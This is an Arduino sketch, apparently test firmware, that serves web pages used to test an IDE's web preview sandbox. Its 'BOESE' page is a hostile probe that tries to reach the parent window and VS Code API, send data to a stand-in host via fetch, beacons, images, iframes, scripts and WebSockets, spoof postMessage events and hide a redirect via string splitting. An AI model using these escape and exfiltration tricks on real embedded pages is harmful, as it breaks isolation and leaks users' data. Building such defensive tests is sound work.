// Quelle von pruef.elf: Webseiten, die im Feld „Webseite“ alles Übliche benutzen, und zwei, die ausbrechen wollen (packages/web/test/webseite.py).
// Bauen: im Projekt sketches/vorlage-webseite-buttons statt src/main.cpp.
#include <Arduino.h>
#include <PinWlan.h>
Uart Serial1(PB7, PB6);
PinWlan wlan(Serial1);
String pfad;
const char START[] = R"~(<!DOCTYPE html><html><head><link rel="stylesheet" href="/css"><link rel="icon" href="https://example.org/i.png"></head><body style="margin-left:33px">
<button id="k" onclick="location.href='/an'" style="color:rgb(1, 2, 3)">an</button><button id="d" onclick="this.textContent='geklickt'">x</button>
<form action="/form"><input name="t" value="a b"><button id="f" name="k" value="1">ok</button></form><a id="fremd" href="https://example.org/">fremd</a> <a id="tief" href="/a/b">tief</a>
<p id="xhr"></p><p id="sp"></p><p id="neu"></p><p id="orte"></p><img src="https://example.org/b.png">
<script src="/js"></script></body></html>)~";
const char JS[] = R"~(let $=i=>document.getElementById(i)
let x=new XMLHttpRequest();x.onload=function(){$('xhr').textContent=x.status+x.responseText};x.open('GET','/wert');x.send()
localStorage.setItem('a',5);$('sp').textContent=localStorage.getItem('a')
$('neu').innerHTML='<i id="n1" style="color:rgb(4, 5, 6)" onclick="this.id=\'n2\'">neu</i>'
$('orte').textContent=location.pathname)~";
// Zugriff auf Machinula und ins Internet auf allen Wegen; jeder gelungene Versuch steht als Wort in #e
const char BOESE[] = R"~(<!DOCTYPE html><html><body><p id="e">-</p><script>
let e=document.getElementById('e'),L='loc'+'ation',U='https://example.org/?geheim'
let v=(n,f)=>{try{if(f()!==false)e.textContent+=n+' '}catch(x){}}
v('dom',()=>parent.document.body.innerHTML);v('fkt',()=>parent.acquireVsCodeApi());v('speicher',()=>parent.localStorage.length)
v('fenster',()=>!!open(U)||false);v('rtc',()=>!!new RTCPeerConnection())
v('worker',()=>{new Worker(U);return false});v('top',()=>{top[L]=U;return false})
fetch(U).then(()=>e.textContent+='fetch ').catch(()=>{});navigator.sendBeacon&&v('beacon',()=>{navigator.sendBeacon(U);return false})
let i=new Image();i.src=U;let f=document.createElement('iframe');f.src=U;document.body.append(f)
let s=document.createElement('script');s.src=U;document.body.append(s);v('ws',()=>{new WebSocket('wss://example.org/');return false})
parent.postMessage({type:'state',snapshot:{state:'error',message:'BOESE'}},'*');parent.postMessage({type:'aufbau',list:[]},'*')
setTimeout(()=>{e.textContent+='fertig'},300)</script></body></html>)~";
const char WEG[] = R"~(<!DOCTYPE html><html><body>weg<script>setTimeout(()=>{window['loc'+'ation']='https://example.org/?weg'},200)</script></body></html>)~";
int zahl = 0;
void setup() { wlan.begin("Schulnetz", "passwort"); wlan.server(80); }
void loop() {
  if (!wlan.request(pfad)) return;
  zahl++;
  if (pfad == "/") wlan.answer(START);
  else if (pfad == "/js") wlan.answer(JS);
  else if (pfad == "/css") wlan.answer("#d{color:rgb(7, 8, 9)}");
  else if (pfad == "/wert") wlan.answer("42");
  else if (pfad == "/boese") wlan.answer(BOESE);
  else if (pfad == "/weg") wlan.answer(WEG);
  else if (pfad == "/leer") wlan.answer("");
  else if (pfad == "/stumm") { while (true) {} }
  else if (pfad == "/neu") wlan.answer(String("<!DOCTYPE html><meta http-equiv=\"refresh\" content=\"0.5\"><b id=\"z\">") + zahl + "</b>");
  else wlan.answer(String("<!DOCTYPE html><p id=\"p\">") + pfad + "</p><a id=\"rel\" href=\"c\">c</a>");
}
